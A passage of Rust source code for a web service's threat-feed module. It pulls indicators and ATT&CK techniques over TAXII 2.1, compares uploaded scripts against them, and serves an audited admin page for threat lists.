//! Threat feeds. Fetches indicators over TAXII 2.1 and checks scripts against them, both when they're
//! uploaded and again when a feed changes. Everything a feed sends is untrusted.
use crate::{
    intake::Reading,
    outcome::When,
    secret::Secret,
    web::{self, WebError},
    AppState,
};
use askama::Template;
use axum::{
    extract::{Path, State},
    http::{HeaderMap, StatusCode},
    response::{Html, IntoResponse, Redirect, Response},
    Form,
};
use brigalow_core::{
    intake::{EventKind, Finding, Intake, Report, Severity},
    intel::{self, Compared, Kind, ListUsed, Match, Mentioned, Observable, OnMatch},
    rbac::Action,
};
use brigalow_store::{
    intel::{Indicator, Technique},
    within, Store, Tenant, Whole, Why,
};
use serde::Deserialize;
use serde_json::Value;
use sha2::Digest;
use std::{path::PathBuf, sync::Arc, time::Duration};
use uuid::Uuid;

const TAXII: &str = "application/taxii+json;version=2.1";
const PAGE: usize = 1000;
const MAX_PAGES: usize = 2000;
const MAX_BODY: usize = 64 * 1_048_576;

#[derive(Clone, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Config {
    pub org: Uuid,
    pub name: String,
    #[serde(default)]
    pub kind: FeedKind,
    /// The collection's own address, ending in /collections/<id>/.
    pub url: String,
    pub username: Option<String>,
    /// Where the password is, or a bearer token when there's no username. Never the value itself.
    /// On Azure, a Key Vault secret's address, read as this managed identity.
    pub secret_url: Option<String>,
    pub client_id: Option<Uuid>,
    /// Anywhere else, a file only Brigalow can read.
    pub secret_file: Option<PathBuf>,
    pub tls_ca_file: Option<PathBuf>,
    #[serde(default = "hourly")]
    pub every_minutes: u32,
    #[serde(default)]
    pub on_match: OnMatch,
    /// Indicators the feed is less sure of than this (0 to 100) aren't used.
    #[serde(default)]
    pub min_confidence: u8,
    /// Domains and addresses that never count, for when a feed lists something you rely on.
    #[serde(default)]
    pub ignore: Vec<String>,
}
/// What a feed is for.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum FeedKind {
    /// Files and addresses that attackers use. Scripts are compared with these.
    #[default]
    Indicators,
    /// MITRE ATT&CK techniques. They explain findings and never decide anything.
    Techniques,
}
fn hourly() -> u32 {
    60
}
fn client(
    tls_ca_file: Option<&PathBuf>,
    timeout: Duration,
) -> Result<reqwest::Client, &'static str> {
    let mut client = reqwest::Client::builder()
        .https_only(true)
        .no_proxy()
        .redirect(reqwest::redirect::Policy::none())
        .connect_timeout(Duration::from_secs(10))
        .timeout(timeout);
    if let Some(path) = tls_ca_file {
        client =
            crate::config::add_ca_bundle(client, path).map_err(|_| "invalid threat feed TLS CA")?;
    }
    client
        .build()
        .map_err(|_| "cannot build threat feed client")
}
pub struct Feed {
    pub org: Uuid,
    pub name: String,
    pub kind: FeedKind,
    pub host: String,
    pub every_minutes: u32,
    pub on_match: OnMatch,
    min_confidence: u8,
    ignore: Vec<String>,
    objects: url::Url,
    client: reqwest::Client,
    username: Option<String>,
    secret: Option<Secret>,
}
pub fn build(configs: &[Config]) -> Result<Vec<Arc<Feed>>, &'static str> {
    let mut seen = std::collections::BTreeSet::new();
    configs
        .iter()
        .map(|c| {
            if !seen.insert((c.org, &c.name)) {
                return Err("each threat feed needs its own name");
            }
            let secret = Secret::new(
                c.secret_url.as_deref(),
                c.secret_file.as_deref(),
                c.client_id,
            )?;
            Feed::new(c, secret).map(Arc::new)
        })
        .collect()
}
impl Feed {
    pub fn new(c: &Config, secret: Option<Secret>) -> Result<Self, &'static str> {
        let named = !c.name.trim().is_empty()
            && c.name.chars().count() <= 80
            && !c.name.chars().any(char::is_control);
        if !named {
            return Err("each threat feed needs its own name");
        }
        if !(5..=10_080).contains(&c.every_minutes) || c.min_confidence > 100 {
            return Err("invalid threat feed timing or confidence");
        }
        let url = url::Url::parse(&c.url).map_err(|_| "invalid threat feed URL")?;
        let collection = url
            .path()
            .split_once("/collections/")
            .map(|(_, rest)| rest.trim_end_matches('/'));
        if url.scheme() != "https"
            || url.host_str().is_none()
            || !url.username().is_empty()
            || url.password().is_some()
            || url.query().is_some()
            || url.fragment().is_some()
            || !collection.is_some_and(|id| !id.is_empty() && !id.contains('/'))
        {
            return Err(
                "a threat feed URL must be an HTTPS address of one collection, without a password",
            );
        }
        if let Some(user) = &c.username {
            if user.is_empty()
                || user.len() > 256
                || user.contains(':')
                || user.chars().any(char::is_control)
            {
                return Err("invalid threat feed username");
            }
            if secret.is_none() {
                return Err("a threat feed username needs a password");
            }
        }
        let objects = format!("{}/objects/", url.as_str().trim_end_matches('/'));
        Ok(Self {
            org: c.org,
            name: c.name.clone(),
            kind: c.kind,
            host: url.host_str().unwrap_or_default().into(),
            every_minutes: c.every_minutes,
            on_match: c.on_match,
            min_confidence: c.min_confidence,
            ignore: c
                .ignore
                .iter()
                .map(|v| {
                    intel::normalise(Kind::Domain, v)
                        .or_else(|| intel::normalise(Kind::Ip, v))
                        .ok_or("a threat feed can only ignore domains and addresses")
                })
                .collect::<Result<_, _>>()?,
            objects: url::Url::parse(&objects).map_err(|_| "invalid threat feed URL")?,
            client: client(c.tls_ca_file.as_ref(), Duration::from_secs(120))?,
            username: c.username.clone(),
            secret,
        })
    }
}
#[derive(Deserialize)]
struct Envelope {
    #[serde(default)]
    more: bool,
    next: Option<String>,
    #[serde(default)]
    objects: Vec<Value>,
}
/// What one page says: every indicator it mentions, the ones we can use, and how many we can't.
#[derive(Default)]
struct Page {
    seen: Vec<String>,
    keep: Vec<Indicator>,
    techniques: Vec<Technique>,
    unused: i64,
}
fn moment(value: &Value) -> Option<i64> {
    let text = value.as_str()?;
    time::OffsetDateTime::parse(text, &time::format_description::well_known::Rfc3339)
        .ok()
        .map(time::OffsetDateTime::unix_timestamp)
}
fn read(objects: &[Value], min_confidence: u8) -> Page {
    let mut page = Page::default();
    for object in objects {
        let (Some("indicator"), Some(id)) = (object["type"].as_str(), object["id"].as_str()) else {
            continue;
        };
        if id.is_empty() || id.len() > 200 || id.chars().any(char::is_control) {
            continue;
        }
        page.seen.push(id.into());
        if object["revoked"].as_bool() == Some(true) {
            continue;
        }
        let sure = object["confidence"]
            .as_u64()
            .is_none_or(|c| c >= u64::from(min_confidence));
        let stix = object["pattern_type"].as_str().is_none_or(|t| t == "stix");
        let found = object["pattern"]
            .as_str()
            .filter(|_| stix && sure)
            .map(intel::pattern)
            .unwrap_or_default();
        if found.is_empty() {
            page.unused += 1;
            continue;
        }
        let name = object["name"]
            .as_str()
            .and_then(|n| crate::people::clean(n, 120))
            .unwrap_or_default();
        // An indicator with thousands of values is a list. Keep it bounded all the same.
        page.keep.extend(
            found
                .into_iter()
                .take(10_000)
                .map(|(kind, value)| Indicator {
                    id: id.into(),
                    kind,
                    value,
                    name: name.clone(),
                    valid_from: moment(&object["valid_from"]),
                    valid_until: moment(&object["valid_until"]),
                }),
        );
    }
    page
}
/// Reads ATT&CK's own objects. Retired techniques are forgotten.
fn read_techniques(objects: &[Value]) -> Page {
    let mut page = Page::default();
    for object in objects {
        let (Some("attack-pattern"), Some(id)) = (object["type"].as_str(), object["id"].as_str())
        else {
            continue;
        };
        if id.is_empty() || id.len() > 200 || id.chars().any(char::is_control) {
            continue;
        }
        page.seen.push(id.into());
        let yes = |key: &str| object[key].as_bool() == Some(true);
        if yes("revoked") || yes("x_mitre_deprecated") {
            continue;
        }
        let list = |key: &str| object[key].as_array().into_iter().flatten();
        let technique = list("external_references")
            .find(|r| r["source_name"] == "mitre-attack")
            .and_then(|r| r["external_id"].as_str())
            .filter(|t| technique_id(t));
        let name = object["name"]
            .as_str()
            .and_then(|n| crate::people::clean(n, 120));
        match (technique, name) {
            (Some(technique), Some(name)) => page.techniques.push(Technique {
                id: id.into(),
                technique: technique.into(),
                name,
                tactics: list("kill_chain_phases")
                    .filter_map(|p| p["phase_name"].as_str())
                    .filter_map(|p| crate::people::clean(&p.replace('-', " "), 60))
                    .take(20)
                    .collect(),
            }),
            _ => page.unused += 1,
        }
    }
    page
}
/// "T1059" or "T1059.001".
fn technique_id(id: &str) -> bool {
    let (main, sub) = id.split_once('.').unwrap_or((id, "000"));
    let digits = |s: &str, n: usize| s.len() == n && s.bytes().all(|b| b.is_ascii_digit());
    main.strip_prefix('T').is_some_and(|m| digits(m, 4)) && digits(sub, 3)
}
impl Feed {
    async fn page(
        &self,
        secret: Option<&str>,
        added_after: Option<&str>,
        next: Option<&str>,
    ) -> Result<(Envelope, Option<String>), &'static str> {
        let mut url = self.objects.clone();
        {
            let mut query = url.query_pairs_mut();
            let wanted = match self.kind {
                FeedKind::Indicators => "indicator",
                FeedKind::Techniques => "attack-pattern",
            };
            query.append_pair("match[type]", wanted);
            query.append_pair("limit", &PAGE.to_string());
            if let Some(after) = added_after {
                query.append_pair("added_after", after);
            }
            if let Some(next) = next {
                query.append_pair("next", next);
            }
        }
        let request = self.client.get(url).header("accept", TAXII);
        let request = match (&self.username, secret) {
            (Some(name), secret) => request.basic_auth(name, secret),
            (None, Some(secret)) => request.bearer_auth(secret),
            (None, None) => request,
        };
        let mut response = request.send().await.map_err(|e| {
            if e.is_timeout() {
                "It took too long to answer."
            } else if e.is_connect() {
                "Brigalow couldn\u{2019}t connect. Check the address, and that its certificate is trusted."
            } else {
                "The connection failed."
            }
        })?;
        match response.status().as_u16() {
            200 => {}
            401 | 403 => {
                return Err("It didn\u{2019}t accept Brigalow\u{2019}s username or password.")
            }
            404 => return Err("There\u{2019}s no collection at that address."),
            406 | 415 => return Err("It doesn\u{2019}t support TAXII 2.1."),
            429 | 503 => return Err("It\u{2019}s too busy. Brigalow will try again."),
            300..=399 => {
                return Err("It redirected Brigalow somewhere else, which isn\u{2019}t allowed.")
            }
            _ => return Err("It answered with an error."),
        }
        let last = response
            .headers()
            .get("x-taxii-date-added-last")
            .and_then(|v| v.to_str().ok())
            .filter(|v| moment(&Value::from(*v)).is_some())
            .map(Into::into);
        let mut body = vec![];
        while let Some(chunk) = response
            .chunk()
            .await
            .map_err(|_| "The connection failed.")?
        {
            if body.len().saturating_add(chunk.len()) > MAX_BODY {
                return Err("It sent more in one page than Brigalow accepts.");
            }
            body.extend_from_slice(&chunk);
        }
        let envelope = serde_json::from_slice(&body)
            .map_err(|_| "It sent something that isn\u{2019}t a TAXII 2.1 answer.")?;
        Ok((envelope, last))
    }
    /// Fetches everything new. Returns whether anything changed. If it stops partway, the next try
    /// starts from the same place, and storing a page twice does no harm.
    async fn fetch(&self, tenant: &Tenant) -> Result<bool, &'static str> {
        const STORE: &str = "Brigalow couldn\u{2019}t save it.";
        let from = tenant
            .threat_feed(&self.name)
            .await
            .map_err(|_| STORE)?
            .added_after;
        let secret = match &self.secret {
            Some(secret) => Some(secret.read().await?),
            None => None,
        };
        let secret = secret.as_ref().map(|s| s.as_str());
        let (mut next, mut latest, mut unused, mut changed) = (None::<String>, None, 0i64, false);
        let mut seen_cursors = std::collections::HashSet::new();
        let mut finished = false;
        for _ in 0..MAX_PAGES {
            let (envelope, last) = self.page(secret, from.as_deref(), next.as_deref()).await?;
            let (min, kind) = (self.min_confidence, self.kind);
            let (page, more, after) = tokio::task::spawn_blocking(move || {
                (
                    match kind {
                        FeedKind::Indicators => read(&envelope.objects, min),
                        FeedKind::Techniques => read_techniques(&envelope.objects),
                    },
                    envelope.more,
                    envelope.next.filter(|n| !n.is_empty() && n.len() <= 2000),
                )
            })
            .await
            .map_err(|_| STORE)?;
            if !page.seen.is_empty() {
                changed = true;
                match kind {
                    FeedKind::Indicators => {
                        tenant
                            .save_indicators(&self.name, &page.seen, &page.keep)
                            .await
                    }
                    FeedKind::Techniques => {
                        tenant
                            .save_techniques(&self.name, &page.seen, &page.techniques)
                            .await
                    }
                }
                .map_err(|_| STORE)?;
            }
            unused = unused.saturating_add(page.unused);
            latest = last.or(latest);
            if !more {
                finished = true;
                break;
            }
            // Without a new cursor, a loop or missing pointer could spin for ever.
            let Some(cursor) = after else {
                return Err("It said there was more, but not where to find it.");
            };
            if !seen_cursors.insert(cursor.clone()) {
                return Err("It said there was more, but kept sending the same pages.");
            }
            next = Some(cursor);
        }
        // A long list carries on from here next time. Without a new place to start, it would never end.
        if !finished && latest.as_deref().is_none_or(|l| Some(l) == from.as_deref()) {
            return Err("It sent more pages than Brigalow accepts.");
        }
        tenant
            .threat_feed_checked(&self.name, Ok((latest.as_deref(), unused)))
            .await
            .map_err(|_| STORE)?;
        Ok(changed)
    }
    pub async fn refresh(&self, tenant: &Tenant) -> Result<bool, brigalow_store::Error> {
        match self.fetch(tenant).await {
            Ok(changed) => Ok(changed),
            Err(problem) => {
                tracing::warn!(feed = %self.name, problem, "threat feed failed; will retry");
                tenant.threat_feed_checked(&self.name, Err(problem)).await?;
                Ok(false)
            }
        }
    }
    pub(crate) fn ignores(&self, m: &Match) -> bool {
        let same = |value: &str, ignored: &str| {
            let value = value
                .strip_prefix('[')
                .and_then(|v| v.strip_suffix(']'))
                .unwrap_or(value)
                .trim_end_matches('.')
                .to_ascii_lowercase();
            let ignored = ignored.trim_end_matches('.').to_ascii_lowercase();
            value == ignored
                || value
                    .strip_suffix(ignored.as_str())
                    .is_some_and(|prefix| prefix.ends_with('.'))
        };
        self.ignore.iter().any(|i| {
            [&m.found, &m.listed].into_iter().any(|v| {
                same(v, i)
                    || url::Url::parse(v)
                        .ok()
                        .and_then(|u| u.host_str().map(|h| same(h, i)))
                        .unwrap_or_default()
            })
        })
    }
}
pub fn of(feeds: &[Arc<Feed>], org: Uuid) -> Vec<Arc<Feed>> {
    feeds.iter().filter(|f| f.org == org).cloned().collect()
}
/// Feeds of one kind, by name.
fn names(feeds: &[Arc<Feed>], kind: FeedKind) -> Vec<String> {
    let wanted = feeds.iter().filter(|f| f.kind == kind);
    wanted.map(|f| f.name.clone()).collect()
}
/// What ATT&CK calls the techniques related to these findings, if a feed has them.
pub(crate) async fn explain(
    feeds: &[Arc<Feed>],
    tenant: &Tenant,
    findings: &[Finding],
) -> Result<Vec<Technique>, brigalow_store::Error> {
    let feeds = names(feeds, FeedKind::Techniques);
    let wanted = brigalow_core::attack::all(findings);
    if feeds.is_empty() || wanted.is_empty() {
        return Ok(vec![]);
    }
    tenant.techniques(&feeds, &wanted).await
}
/// What a file is and mentions. Slow for a very large script, so never call it on an async thread.
fn read_file(name: &str, content: &[u8]) -> (Vec<Observable>, bool) {
    use brigalow_core::intake::Kind as File;
    let text = brigalow_crypto::artifact::source(name, content).unwrap_or_default();
    // Elsewhere, names such as setup.exe look like websites.
    let text = match brigalow_core::intake::kind(name) {
        File::Script => text,
        File::Macros => brigalow_core::macros::spoken(&text),
        File::Program => brigalow_core::programs::links(&text),
    };
    let (mut all, too_many) = intel::observables(&text);
    let file = [
        (Kind::Sha256, format!("{:x}", sha2::Sha256::digest(content))),
        (Kind::Sha1, format!("{:x}", sha1::Sha1::digest(content))),
        (Kind::Md5, format!("{:x}", md5::Md5::digest(content))),
    ];
    all.extend(file.map(|(kind, value)| Observable {
        kind,
        value,
        line: None,
    }));
    (all, too_many)
}
/// Compares an upload with every list. An error means it wasn't compared, so it mustn't be signed.
pub(crate) async fn check(
    feeds: &[Arc<Feed>],
    tenant: &Whole,
    id: Uuid,
    (name, content): (String, Vec<u8>),
    report: &Report,
) -> Result<(Vec<Finding>, Compared), brigalow_store::Error> {
    let (mut all, too_many) = tokio::task::spawn_blocking(move || read_file(&name, &content))
        .await
        .map_err(|_| brigalow_store::Error::Invalid)?;
    // Addresses the script really tried to reach, however it hid them in the code.
    for event in report.events() {
        if event.kind == EventKind::Network {
            let address = event.detail.split(' ').next().unwrap_or_default();
            if let Some(value) = intel::normalise(Kind::Ip, address) {
                if !all.iter().any(|o| o.kind == Kind::Ip && o.value == value) {
                    all.push(Observable {
                        kind: Kind::Ip,
                        value,
                        line: None,
                    });
                }
            }
        }
    }
    tenant.save_observables(id, &all).await?;
    let mut places: Vec<_> = all.iter().filter(|o| !o.kind.is_file()).collect();
    places.sort_by_key(|o| (o.line.unwrap_or(u32::MAX), o.kind));
    let mut compared = Compared {
        mentions: places.len(),
        shown: places
            .iter()
            .take(20)
            .map(|o| Mentioned {
                value: o.value.chars().take(200).collect(),
                line: o.line,
            })
            .collect(),
        ..Default::default()
    };
    let lists = names(feeds, FeedKind::Indicators);
    if lists.is_empty() {
        return Ok((vec![], compared));
    }
    let mut findings = vec![];
    let note = |severity, detail: String| Finding {
        rule: "threat-list-status".into(),
        severity,
        detail,
        line: None,
    };
    if too_many {
        findings.push(note(
            Severity::Medium,
            "Mentions more addresses than Brigalow can check against threat lists".into(),
        ));
    }
    let mut more = false;
    for m in tenant.listed(&lists, &all).await? {
        if let Some(feed) = feeds.iter().find(|f| f.name == m.feed && !f.ignores(&m)) {
            if compared.matches.len() < 50 {
                findings.push(m.finding(feed.on_match));
                compared.matches.push(m);
            } else {
                more = true;
            }
        }
    }
    if more {
        // Whoever approves it hasn't seen the rest, so those can still stop it later.
        findings.push(note(
            Severity::Medium,
            "Matches more than 50 threat list entries. Only the first 50 are shown".into(),
        ));
    }
    for name in lists {
        let state = tenant.threat_feed(&name).await?;
        if state.checked_at.is_none() {
            findings.push(note(
                Severity::Info,
                format!(
                    "The {name} threat list hasn\u{2019}t loaded yet, so it wasn\u{2019}t used"
                ),
            ));
        } else if state.failing_since.is_some() {
            findings.push(note(
                Severity::Info,
                format!(
                    "The {name} threat list couldn\u{2019}t be updated, so an older copy was used"
                ),
            ));
        }
        compared.lists.push(ListUsed {
            name,
            entries: state.indicators,
            updated: state.checked_at,
        });
    }
    Ok((findings, compared))
}
/// Signed scripts a feed has listed since, each with its newest match that nobody has chosen to ignore.
pub(crate) async fn late(
    feeds: &[Arc<Feed>],
    tenant: &Tenant,
    intake: Option<Uuid>,
) -> Result<Vec<brigalow_store::intel::LateMatch>, brigalow_store::Error> {
    let one = intake.as_ref().map(std::slice::from_ref);
    late_among(feeds, tenant, one, 100).await
}
/// The same, for some files, or for all of them.
pub(crate) async fn late_among(
    feeds: &[Arc<Feed>],
    tenant: &Tenant,
    files: Option<&[Uuid]>,
    most: usize,
) -> Result<Vec<brigalow_store::intel::LateMatch>, brigalow_store::Error> {
    if feeds.is_empty() {
        return Ok(vec![]);
    }
    // Ones that don't count any more mustn't use up the limit.
    let mut all = tenant.late_matches(files, 100_000).await?;
    all.retain(|l| {
        feeds
            .iter()
            .any(|f| f.name == l.found.feed && !f.ignores(&l.found))
    });
    // One that's still on a list says more than one that was taken out.
    let mut still: std::collections::BTreeSet<Uuid> = all
        .iter()
        .filter(|l| !l.withdrawn)
        .map(|l| l.intake)
        .collect();
    all.retain(|l| !l.withdrawn || !still.contains(&l.intake));
    still.clear();
    all.retain(|l| still.insert(l.intake));
    all.truncate(most);
    Ok(all)
}
/// Longer than the biggest list takes to load, but not for ever.
const LONGEST: Duration = Duration::from_secs(12 * 3600);
/// Runs until the server stops: refreshes each feed when it's due, then looks again at signed scripts.
pub async fn run(store: Store, org: Uuid, feeds: Vec<Arc<Feed>>) {
    let tenant = store.whole(org, Why::ThreatLists);
    loop {
        if let Err(why) = within(LONGEST, tick(&tenant, &feeds)).await {
            tracing::warn!(%why, "threat feed upkeep failed; will retry");
        }
        tokio::time::sleep(Duration::from_secs(30)).await;
    }
}
pub async fn tick(tenant: &Whole, feeds: &[Arc<Feed>]) -> Result<(), brigalow_store::Error> {
    // Scripts from before there were feeds, a few at a time.
    for id in tenant.unread_scripts().await? {
        if let Some((listed, Some(content))) = tenant.intake(id).await? {
            let name = listed.intake.name;
            let (all, _) = tokio::task::spawn_blocking(move || read_file(&name, &content))
                .await
                .map_err(|_| brigalow_store::Error::Invalid)?;
            tenant.save_observables(id, &all).await?;
        }
    }
    for feed in feeds {
        let state = tenant.threat_feed(&feed.name).await?;
        let every = i64::from(feed.every_minutes) * 60;
        // After a failure, try again within five minutes.
        let wait = if state.failing_since.is_some() {
            every.min(300)
        } else {
            every
        };
        let due = state
            .tried_at
            .is_none_or(|t| t.saturating_add(wait) <= crate::auth::now());
        if due {
            feed.refresh(tenant).await?;
        }
    }
    compare_signed(tenant, feeds).await
}
/// Does the look below for everyone before the server answers anyone, and returns whether it finished. It's quick unless a
/// great many files are on a list. Then the rest are found while the site is up.
pub async fn first_look(store: &Store, feeds: &[Arc<Feed>], most: Duration) -> bool {
    let all = async {
        for org in feeds
            .iter()
            .map(|f| f.org)
            .collect::<std::collections::BTreeSet<_>>()
        {
            compare_signed(&store.whole(org, Why::ThreatLists), &of(feeds, org)).await?;
        }
        Ok::<_, brigalow_store::Error>(())
    };
    match tokio::time::timeout(most, all).await {
        Ok(Ok(())) => return true,
        Ok(Err(why)) => {
            tracing::warn!(%why, "couldn't compare signed files with the threat lists; will retry");
        }
        Err(_) => tracing::warn!("still comparing signed files with the threat lists"),
    }
    false
}
/// Looks for signed scripts that are on a list now. An administrator may have just chosen to ignore one address in a
/// script that has another listed one.
pub async fn compare_signed(
    tenant: &Whole,
    feeds: &[Arc<Feed>],
) -> Result<(), brigalow_store::Error> {
    compare_besides(tenant, feeds, None).await
}
/// The same, as if this entry of this list didn't count.
async fn compare_besides(
    tenant: &Whole,
    feeds: &[Arc<Feed>],
    besides: Option<(&str, &str)>,
) -> Result<(), brigalow_store::Error> {
    let indicator_feeds = names(feeds, FeedKind::Indicators);
    if !indicator_feeds.is_empty() {
        let ignored = |m: &Match| {
            besides.is_some_and(|(feed, listed)| m.feed == feed && m.listed == listed)
                || feeds.iter().any(|f| f.name == m.feed && f.ignores(m))
        };
        // It records some at a time.
        while !tenant
            .find_late_matches(&indicator_feeds, ignored)
            .await?
            .is_empty()
        {}
    }
    Ok(())
}

/// Whether anything known to be harmful was found, and exactly what was compared.
pub(crate) struct Indicators {
    pub tone: &'static str,
    pub label: &'static str,
    pub heading: &'static str,
    pub malware: String,
    pub file: String,
    pub addresses: String,
    pub sandbox: String,
    /// Each address, and where it is.
    pub shown: Vec<(String, String)>,
    /// Name, number of entries, and when each list was last known to be right.
    pub lists: Vec<(String, String, When)>,
}
/// `None` until the checks have finished.
pub(crate) fn indicators(intake: &Intake, reading: &Reading) -> Option<Indicators> {
    let report = intake.report.as_ref()?;
    let none = Compared::default();
    let compared = intake.compared.as_ref().unwrap_or(&none);
    let any_lists = compared.loaded().next().is_some();
    let malware = report.antivirus.infected.as_ref();
    let (files, places): (Vec<_>, Vec<_>) = compared.matches.iter().partition(|m| m.kind.is_file());
    let (tone, label, heading) = if malware.is_some() || !compared.matches.is_empty() {
        ("bad", "Found", "Indicators of compromise found")
    } else if any_lists {
        (
            "ok",
            "None found",
            "No known indicators of compromise found",
        )
    } else {
        (
            "",
            "Partly checked",
            "No malware found, but addresses weren\u{2019}t compared",
        )
    };
    let each = |all: &[&Match], what: fn(&Match) -> &str| {
        let mut seen: Vec<_> = all.iter().map(|m| what(m)).collect();
        seen.dedup();
        seen.join(", ")
    };
    use brigalow_core::intake::Kind as File;
    let kind = brigalow_core::intake::kind(&intake.name);
    let run = &report.detonation;
    let mut tried: Vec<_> = report
        .events()
        .filter(|e| e.kind == EventKind::Network)
        .map(|e| e.detail.as_str())
        .collect();
    tried.dedup();
    let blocked = malware.is_some() || report.findings.iter().any(|f| f.severity == Severity::High);
    Some(Indicators {
        tone,
        label,
        heading,
        malware: malware.map_or_else(|| "No match".into(), |name| format!("Matched {name}")),
        file: if !files.is_empty() {
            format!("On {}", each(&files, |m| &m.feed))
        } else if any_lists {
            "Its fingerprints aren\u{2019}t on a threat list".into()
        } else {
            "Not compared with a threat list".into()
        },
        addresses: match (compared.mentions, places.is_empty()) {
            (_, false) => format!("On a threat list: {}", each(&places, |m| &m.found)),
            (0, _) if intake.compared.is_none() => "Not looked for when this was checked".into(),
            (0, _) => "It doesn\u{2019}t mention any".into(),
            (n, _) if any_lists => format!("{n} compared. None are on a threat list"),
            (n, _) => format!("{n} found, but not compared with a threat list"),
        },
        sandbox: if kind == File::Macros {
            "Not run. Brigalow can\u{2019}t run macros, so reading them is the main check".into()
        } else if kind == File::Program {
            "Not run. Brigalow can\u{2019}t run Windows programs".into()
        } else if brigalow_core::intake::is_formatting(&intake.name) {
            "Not run. PowerShell only runs the code in it when it shows something, so reading it is the main check".into()
        } else if !brigalow_core::intake::can_run(&intake.name) {
            "Not run. PowerShell reads this kind of file, and never runs it".into()
        } else if !tried.is_empty() {
            let more = tried.len().saturating_sub(10);
            tried.truncate(10);
            let more = if more > 0 {
                format!(" and {more} more")
            } else {
                String::new()
            };
            format!("Tried to reach {}{more}", tried.join(", "))
        } else if blocked {
            "Not run, because the script was already blocked".into()
        } else if run.timed_out || !run.completed {
            "None seen, but the run didn\u{2019}t finish".into()
        } else {
            "It didn\u{2019}t try to connect to anything".into()
        },
        shown: compared
            .shown
            .iter()
            .map(|m| {
                let place = m.line.map(|l| reading.place(l)).unwrap_or_default();
                (m.value.clone(), place)
            })
            .collect(),
        lists: compared
            .loaded()
            .filter_map(|l| Some((l.name.clone(), thousands(l.entries), When(l.updated?))))
            .collect(),
    })
}
pub(crate) struct FeedView {
    pub name: String,
    pub host: String,
    pub kind: FeedKind,
    pub blocks: bool,
    pub checked: Option<When>,
    pub failing: Option<(When, String)>,
    pub indicators: String,
}
pub(crate) struct LateView {
    pub id: Uuid,
    pub script: String,
    pub found: String,
    pub feed: String,
    pub at: When,
}
#[derive(Template)]
#[template(path = "threats.html")]
pub(crate) struct ThreatsTemplate {
    pub shell: web::Shell,
    pub feeds: Vec<FeedView>,
    pub late: Vec<LateView>,
    /// How many there are, however many are shown.
    pub late_count: usize,
    pub withdrawn: Vec<Withdrawn>,
    /// Whether this person may decide about those.
    pub can_allow: bool,
}
/// An entry that a list has taken out, and the signed files that are still blocked because of it.
pub(crate) struct Withdrawn {
    pub feed: String,
    pub listed: String,
    pub count: usize,
    /// The first few.
    pub files: Vec<(Uuid, String)>,
}
/// Files that are on a list now, and entries that their list has taken out since.
fn sorted(
    all: Vec<brigalow_store::intel::LateMatch>,
) -> (Vec<brigalow_store::intel::LateMatch>, Vec<Withdrawn>) {
    const SHOWN: usize = 5;
    let (gone, still): (Vec<_>, Vec<_>) = all.into_iter().partition(|l| l.withdrawn);
    let mut entries: std::collections::BTreeMap<(String, String), Withdrawn> = Default::default();
    for l in gone {
        let (feed, listed) = (l.found.feed, l.found.listed);
        let entry = entries
            .entry((feed.clone(), listed.clone()))
            .or_insert(Withdrawn {
                feed,
                listed,
                count: 0,
                files: vec![],
            });
        entry.count += 1;
        if entry.files.len() < SHOWN {
            entry.files.push((l.intake, l.script));
        }
    }
    (still, entries.into_values().collect())
}
#[derive(Deserialize)]
pub struct AllowForm {
    csrf: String,
    feed: String,
    listed: String,
    #[serde(default)]
    reason: String,
}
/// An administrator lets people use files again that only an entry its list has taken out was blocking. They aren't signed
/// or approved by this: each of them was already. Everything else that blocks a file still does.
pub async fn allow(
    State(state): State<AppState>,
    Path(org): Path<Uuid>,
    headers: HeaderMap,
    Form(form): Form<AllowForm>,
) -> web::Result<Response> {
    web::check_origin(&state, &headers)?;
    let session = web::session(&state, &headers, org).await?;
    web::csrf(&session, Some(&form.csrf))?;
    if !session.principal.allows(Action::ManageIdentity) {
        return Err(WebError(StatusCode::FORBIDDEN));
    }
    let refuse = |heading: &'static str, advice: &'static str| {
        let page = web::ErrorTemplate {
            marking: state.portal.marking,
            heading,
            advice: advice.into(),
            support: None,
            actions: vec![(format!("/orgs/{org}/threats"), "Go back to Threat lists")],
        };
        let page = page.render().map(Html);
        let page = page.map_err(|_| WebError(StatusCode::INTERNAL_SERVER_ERROR))?;
        Ok((StatusCode::UNPROCESSABLE_ENTITY, page).into_response())
    };
    let reason =
        crate::people::clean(&form.reason, 1000).filter(|r| brigalow_core::approvals::explains(r));
    let Some(reason) = reason else {
        return refuse(
            "Say why",
            "Nothing was changed. The reason goes in the audit log, so use more than one word. For example, say who checked with the list\u{2019}s owner.",
        );
    };
    crate::confirm::needed(&session)?;
    let tenant = state.store.whole(org, Why::ThreatLists);
    let actor = &session.principal.actor;
    // Only one match is on record for each file. Whatever else these are on a list for has to be there too before this one
    // stops counting, or people could get them in the meantime.
    let feeds = of(&state.portal.threats, org);
    compare_besides(&tenant, &feeds, Some((&form.feed, &form.listed))).await?;
    match tenant
        .clear_withdrawn(actor, &form.feed, &form.listed, &reason)
        .await
    {
        Ok(_) => Ok(Redirect::to(&format!("/orgs/{org}/threats")).into_response()),
        Err(brigalow_store::Error::Conflict) => refuse(
            "Nothing was changed",
            "The list has that entry again, or somebody else has already decided. Go back to see how it is now.",
        ),
        Err(other) => Err(other.into()),
    }
}
pub(crate) fn thousands(number: i64) -> String {
    let digits = number.unsigned_abs().to_string();
    let mut out = String::new();
    if number < 0 {
        out.push('-');
    }
    for (i, digit) in digits.chars().enumerate() {
        if i > 0 && (digits.len() - i).is_multiple_of(3) {
            out.push(',');
        }
        out.push(digit);
    }
    out
}
pub async fn page(
    State(state): State<AppState>,
    Path(org): Path<Uuid>,
    headers: HeaderMap,
) -> web::Result<Html<String>> {
    let session = web::session(&state, &headers, org).await?;
    if !session.principal.allows(Action::Audit) {
        return Err(WebError(StatusCode::FORBIDDEN));
    }
    let tenant = state.store.whole(org, Why::ThreatLists);
    let configured = of(&state.portal.threats, org);
    let mut feeds = vec![];
    for feed in &configured {
        let now = tenant.threat_feed(&feed.name).await?;
        feeds.push(FeedView {
            name: feed.name.clone(),
            host: feed.host.clone(),
            kind: feed.kind,
            blocks: feed.on_match == OnMatch::Block,
            checked: now.checked_at.map(When),
            failing: now.failing_since.map(When).zip(now.problem),
            indicators: thousands(now.indicators),
        });
    }
    let (still, withdrawn) = sorted(late_among(&configured, &tenant, None, 100_000).await?);
    let late_count = still.len();
    let late = still
        .into_iter()
        .take(100)
        .map(|l| LateView {
            id: l.intake,
            script: l.script,
            found: if l.found.kind.is_file() {
